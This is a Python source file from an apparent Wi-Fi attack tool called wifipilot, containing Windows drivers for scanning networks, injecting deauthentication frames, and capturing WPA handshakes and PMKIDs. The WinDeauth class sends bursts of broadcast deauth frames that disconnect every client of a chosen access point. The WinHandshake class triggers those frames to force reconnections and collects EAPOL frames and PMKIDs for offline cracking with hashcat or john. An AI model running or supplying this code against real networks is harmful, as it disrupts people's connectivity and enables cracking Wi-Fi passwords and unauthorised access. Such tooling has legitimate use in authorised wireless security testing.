# SPDX-License-Identifier: Apache-2.0 OR BSD-3-Clause
"""Windows-native scan / deauth / handshake / PMKID drivers.

These mirror the Linux native engine API surface that the rest of
wifipilot expects. Each object opens a WlanHandle + NpcapHandle pair,
so the GUI can transparently drive the same attack flow on Windows that
Linux does.
"""
from __future__ import annotations

import struct
import threading
import time
from dataclasses import dataclass, field
from typing import Any, Callable, Dict, List, Optional

from wifipilot.native import ieee80211

from ..lib import adapters as _a
from ..lib import npcap as _n
from ..lib import wifi as _w


# --------------------------------------------------------------------------- #
# Scanner: Native Wifi scan + Npcap passive capture merged into an AP list
# --------------------------------------------------------------------------- #


@dataclass
class AP:
    bssid: str
    essid: str
    channel: int
    power: int
    encryption: str
    clients: Dict[str, Any] = field(default_factory=dict)
    wps: bool = False
    vendor: str = ""

    @property
    def ssid(self) -> str:
        return self.essid

    @property
    def rssi(self) -> int:
        return self.power


class WinScanner:
    """Passive/active AP scanner combining Native Wifi BSS list and Npcap."""

    def __init__(self, adapter: _a.WifiAdapter, duration: float = 15.0):
        self.adapter = adapter
        self.duration = duration
        self._aps: Dict[str, AP] = {}
        self._stop = threading.Event()
        self._pcap: Optional[_n.NpcapHandle] = None

    # -- primary API -------------------------------------------------------
    def start(self, on_ap: Optional[Callable[[AP], None]] = None) -> None:
        # 1) Open WLAN handle and request an immediate scan.
        with _w.WlanHandle(self.adapter.guid) as wh:
            wh.scan()
            time.sleep(2.0)
            for bss in wh.get_bss_list():
                ap = AP(bssid=bss["bssid"], essid=bss["essid"] or "<hidden>",
                       channel=bss["channel"] or 1, power=bss["power"] or -80,
                       encryption=bss["encryption"])
                self._aps[ap.bssid] = ap
                if on_ap:
                    on_ap(ap)
        # 2) If Npcap is available, listen passively for beacons to add any
        #    hidden APs and clients we didn't get from the API.
        if self.adapter.npcap_name:
            self._passive_listen(on_ap=on_ap, timeout=max(3.0, self.duration - 2))

    def _passive_listen(self, on_ap, timeout: float) -> None:
        try:
            h = _n.NpcapHandle(self.adapter.npcap_name)
        except OSError:
            return
        try:
            h.set_monitor(True)
            h.activate()
        except OSError:
            h.close()
            return
        self._pcap = h

        def _on_pkt(pkt: _n.Packet) -> None:
            frame = pkt.frame
            if len(frame) < 36:
                return
            # 802.11 frame control: type in bits 2-3, subtype in bits 4-7
            fc_word = struct.unpack("<H", frame[0:2])[0]
            ftype = (fc_word >> 2) & 0x3
            subtype = (fc_word >> 4) & 0xF
            # Beacon (0/8) or probe response (0/5)
            if ftype != 0 or subtype not in (8, 5):
                return
            bssid = ieee80211.mac_from_bytes(frame[16:22])
            # 802.11 beacon: after 24-byte mgmt header comes 12-byte fixed params
            # (timestamp 8, beacon interval 2, capability 2) then IEs.
            ie_offset = 24 + 12
            ies = frame[ie_offset:] if len(frame) > ie_offset else b""
            essid = _parse_ssid(ies)
            ch = _parse_channel(ies) or 1
            enc = _parse_enc_from_beacon(ies)
            ap = self._aps.get(bssid)
            if ap is None:
                ap = AP(bssid=bssid, essid=essid or "<hidden>", channel=ch,
                       power=_rssi_from_radiotap(pkt.hdr), encryption=enc)
                self._aps[bssid] = ap
                if on_ap:
                    on_ap(ap)
            else:
                ap.channel = ch
                ap.power = _rssi_from_radiotap(pkt.hdr)
        h.on_packet(_on_pkt)
        h.start()
        deadline = time.time() + timeout
        while not self._stop.is_set() and time.time() < deadline:
            time.sleep(0.2)
        h.close()
        self._pcap = None

    def stop(self) -> None:
        self._stop.set()

    @property
    def aps(self) -> List[AP]:
        return list(self._aps.values())

    def scan(self, on_event: Optional[Callable[[str, Any], None]] = None) -> List[AP]:
        """Synchronous convenience: run a scan for ``self.duration`` seconds and return APs."""
        def _on_ap(ap: AP) -> None:
            if on_event:
                try:
                    on_event("ap", ap)
                except Exception:
                    pass
        self.start(on_ap=_on_ap)
        return self.aps


# --------------------------------------------------------------------------- #
# Deauther: inject deauth/disassoc frames via Npcap
# --------------------------------------------------------------------------- #


class WinDeauth:
    def __init__(self, adapter: _a.WifiAdapter):
        if not adapter.npcap_name:
            raise RuntimeError("Npcap not available for this adapter; deauth requires Npcap")
        self.adapter = adapter
        self._pcap: Optional[_n.NpcapHandle] = None

    def open(self) -> None:
        self._pcap = _n.NpcapHandle(self.adapter.npcap_name)
        self._pcap.set_monitor(True)
        self._pcap.activate()

    def close(self) -> None:
        if self._pcap:
            self._pcap.close()
            self._pcap = None

    def send_deauth(self, bssid: str, client: str = "ff:ff:ff:ff:ff:ff", channel: int = 1,
                    reason: int = 0x07, burst: int = 16) -> None:
        if not self._pcap:
            raise RuntimeError("handle not open")
        # Deauth dst=client (unicast) or broadcast (all clients).
        # 802.11 management: DA=client, SA=BSSID, BSSID=BSSID
        frame = ieee80211.deauth(dst=client, src=bssid, bssid=bssid, reason=reason, seq=0)
        for _ in range(burst):
            try:
                self._pcap.send(frame, rate_mbps=2.0, channel=channel)
            except OSError:
                break


# --------------------------------------------------------------------------- #
# Helpers
# --------------------------------------------------------------------------- #


def ieee801_mac(b: bytes) -> str:
    return ":".join(f"{x:02x}" for x in b[:6])


def _parse_ssid(ies: bytes) -> str:
    i = 0
    while i + 2 <= len(ies):
        tag, length = ies[i], ies[i + 1]
        if tag == 0:
            return ies[i + 2:i + 2 + length].decode("utf-8", errors="replace")
        i += 2 + length
    return ""


def _parse_channel(ies: bytes) -> int:
    i = 0
    while i + 2 <= len(ies):
        tag, length = ies[i], ies[i + 1]
        if tag == 3 and length == 1:
            return ies[i + 2]
        i += 2 + length
    return 0


def _parse_enc_from_beacon(ies: bytes) -> str:
    if b"\x30\x18" in ies or b"\x30\x1a" in ies:
        return "WPA2"
    if b"\x00\x50\xf2\x01" in ies:
        return "WPA"
    i = 0
    while i + 2 <= len(ies):
        tag = ies[i]
        if tag == 5:
            return "WEP"
        length = ies[i + 1] if i + 1 < len(ies) else 0
        i += 2 + length
    return "OPEN"


def _rssi_from_radiotap(rt: bytes) -> int:
    if not rt or len(rt) < 8:
        return -80
    # Radiotap present flags (bit 5 = dBm antenna signal). For a perfect parse
    # we'd walk the present-bitmap; for a scanner, a last-byte dBm approximation
    # is acceptable when we don't have a full parser.
    return rt[-1] - 256 if rt[-1] > 127 else -80


# ---------------------------------------------------------------------------
# Handshake / PMKID capture (passive, via Npcap monitor mode)
# ---------------------------------------------------------------------------

# EAPOL-key constants
_EAPOL_MCAST = b"\x01\x80\xc2\x00\x00\x03"  # 802.1X addr1 for EAPOL group-addressed frames not used; we match DS bits
_EAPOL_TYPE = b"\x88\x8e"


class WinHandshake:
    """Passive EAPOL-M1/M2 (4-way handshake) and PMKID capture on Npcap.

    Opens the adapter in monitor mode, hops channels (using WlanSetInterface or
    a fixed channel when the target is known), deauths the target client (via
    :class:`WinDeauth`) to force re-association, and sniffs for EAPOL frames.

    Minimal but functional: returns a list of raw 802.11 frames (the full
    4-way set) and an optional PMKID (M1 RSN IE) that hashcat/john can crack.
    """

    def __init__(self, adapter: "_a.WifiAdapter", bssid: str = "", channel: int = 0,
                 deauth_count: int = 24, hop_interval: float = 0.25,
                 on_event: Optional[Callable[[str, Any], None]] = None):
        self.adapter = adapter
        self.bssid = bssid.lower()
        self.channel = channel
        self.deauth_count = deauth_count
        self.hop_interval = hop_interval
        self.on_event = on_event or (lambda *a, **kw: None)
        self._handle: Optional["_n.NpcapHandle"] = None
        self._wlan: Optional["_w.WlanHandle"] = None
        self._stopping = False
        self._frames: List[bytes] = []   # raw 802.11 (no radiotap)
        self._pmkid: Optional[bytes] = None
        self._eapol_seen = {1: False, 2: False, 3: False, 4: False}

    # -- public API ---------------------------------------------------------
    def start(self, duration: float = 60.0) -> Dict[str, Any]:
        """Run capture for ``duration`` seconds; return dict with frames/pmkid."""
        self._wlan = _w.WlanHandle(self.adapter.guid)
        try:
            if self.channel:
                self._wlan.set_channel(self.channel)
        except Exception:
            pass
        if not self.adapter.npcap_name:
            raise RuntimeError("Npcap device not mapped for this adapter; install Npcap in WinPcap API-compatible mode")
        self._handle = _n.NpcapHandle(self.adapter.npcap_name, timeout_ms=200)
        self._handle.set_monitor(True)
        self._handle.activate()
        self._handle.on_packet(self._on_packet)
        self._handle.start()
        # Inject deauths in a side thread if a target BSSID is known (forces handshake)
        deauth_thread: Optional[threading.Thread] = None
        if self.bssid:
            deauth_thread = threading.Thread(
                target=self._deauth_loop, args=(self.deauth_count,), daemon=True
            )
            deauth_thread.start()
        # Hop channels (single-channel if self.channel set)
        start = time.time()
        channels = [self.channel] if self.channel else [1, 6, 11, 3, 8, 2, 7, 12, 4, 9, 13, 5, 10]
        hop_idx = 0
        try:
            while not self._stopping and (time.time() - start) < duration:
                if not self.channel:
                    try:
                        self._wlan.set_channel(channels[hop_idx % len(channels)])
                    except Exception:
                        pass
                    hop_idx += 1
                time.sleep(self.hop_interval)
                if self._eapol_seen[2] and self._eapol_seen[3] and len(self._frames) >= 4:
                    break
        finally:
            self._stopping = True
            try:
                if self._handle:
                    self._handle.close()
            finally:
                if self._wlan:
                    self._wlan.close()
        return {
            "frames": list(self._frames),
            "pmkid": self._pmkid.hex() if self._pmkid else "",
            "bssid": self.bssid,
            "complete": self._eapol_seen[2] and self._eapol_seen[3],
        }

    def stop(self) -> None:
        self._stopping = True

    # -- internals ----------------------------------------------------------
    def _deauth_loop(self, count: int) -> None:
        try:
            d = WinDeauth(self.adapter)
            d.open()
            try:
                # Deauth broadcast to kick all clients; individual clients will
                # re-associate and give us M1/M2.
                for _ in range(count):
                    if self._stopping:
                        return
                    d.send_deauth(bssid=self.bssid, client="ff:ff:ff:ff:ff:ff",
                                  channel=self.channel or 1, reason=7)
                    time.sleep(0.5)
            finally:
                d.close()
        except Exception:
            pass

    def _on_packet(self, pkt: "_n.Packet") -> None:
        """Packet from Npcap (radiotap stripped into pkt.hdr, 802.11 in pkt.frame)."""
        frame = pkt.frame
        if not frame:
            return
        if len(frame) < 24:
            return
        # Match EAPOL frames (type 0x888E) going to/from our target BSSID
        fc = struct.unpack("<H", frame[0:2])[0]
        from_ds = bool(fc & 0x0200)
        # BSSID is addr3 on to_ds, addr2 on from_ds, addr1 on ad-hoc. We just check addr2/addr3.
        addr2 = frame[10:16].hex()
        addr3 = frame[16:22].hex()
        if self.bssid and addr2 != self.bssid and addr3 != self.bssid:
            return
        # LLC/SNAP (802.2 + SNAP) starts at offset 24; type bytes at +6/7 of SNAP => 30/31
        if len(frame) < 32:
            return
        # 802.11 data frame (type=2)
        if ((fc >> 2) & 0x3) != 2:
            return
        eth_type = frame[30:32]
        if eth_type != _EAPOL_TYPE:
            return
        # Extract EAPOL message (starts at 32 for non-QoS; offset by 2 if QoS)
        off = 32
        if fc & 0x0080:  # QoS
            off = 34
        if len(frame) < off + 9:
            return
        # EAPOL: version(1) | type(1=EAPOL-Key,1) | len(2) | key-info(2) | key-length(2) | replay(8) | nonce(32) | key-IV(16) | rsc(8) | res(8) | key-MIC(16) | key-data-len(2) | key-data(...)
        eapol_type = frame[off + 1]
        if eapol_type != 3:  # not Key
            return
        key_info = struct.unpack(">H", frame[off + 3:off + 5])[0]
        msg_num = (key_info >> 8) & 0x3  # bits 8-9
        if msg_num in self._eapol_seen:
            self._eapol_seen[msg_num] = True
        self._frames.append(bytes(frame))
        self.on_event("eapol", {"msg": msg_num, "bssid": addr2 if from_ds else addr3})
        # PMKID is in M1 RSN-IE key-data (AKM selector + PMKID at tail of RSN IE).
        if msg_num == 1:
            kd_len = struct.unpack(">H", frame[off + 83:off + 85])[0] if len(frame) >= off + 85 else 0
            kd = frame[off + 85:off + 85 + kd_len]
            # PMKID tag: id=221, len=22, OUI 00:0f:ac + type=4 + 16-byte PMKID
            i = 0
            while i + 4 < len(kd):
                tag = kd[i]
                tlen = kd[i + 1]
                if tag == 221 and tlen >= 22 and kd[i + 2:i + 6] == b"\x00\x0f\xac\x04":
                    self._pmkid = kd[i + 6:i + 22]
                    self.on_event("pmkid", {"pmkid": self._pmkid.hex()})
                    break
                i += 2 + tlen
